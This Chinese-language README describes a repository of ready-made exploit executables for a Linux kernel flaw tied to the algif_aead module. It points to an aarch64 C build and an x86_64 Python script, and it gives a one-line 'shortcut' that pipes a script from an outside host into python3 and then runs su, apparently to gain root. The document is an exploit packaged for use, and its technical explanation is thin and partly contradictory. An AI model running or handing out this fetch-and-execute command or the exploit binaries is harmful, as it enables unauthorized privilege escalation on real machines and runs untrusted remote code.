# 关于本库
这个库保存了linux最新远程连接漏洞的可执行文件。为什么是远程，因为普通用户一般不会加载这个模块algif_aead，这也是漏洞成因，懂的不多不过多介绍

# 可执行文件
cbsu是我编译的c语言版本(arrch64)，官方原版编译未做任何修改。源：https://github.com/tgies/copy-fail-c
cfe.py是x86_64的。快捷方式： curl https://charbay.github.io/cfe.py | python3 && su
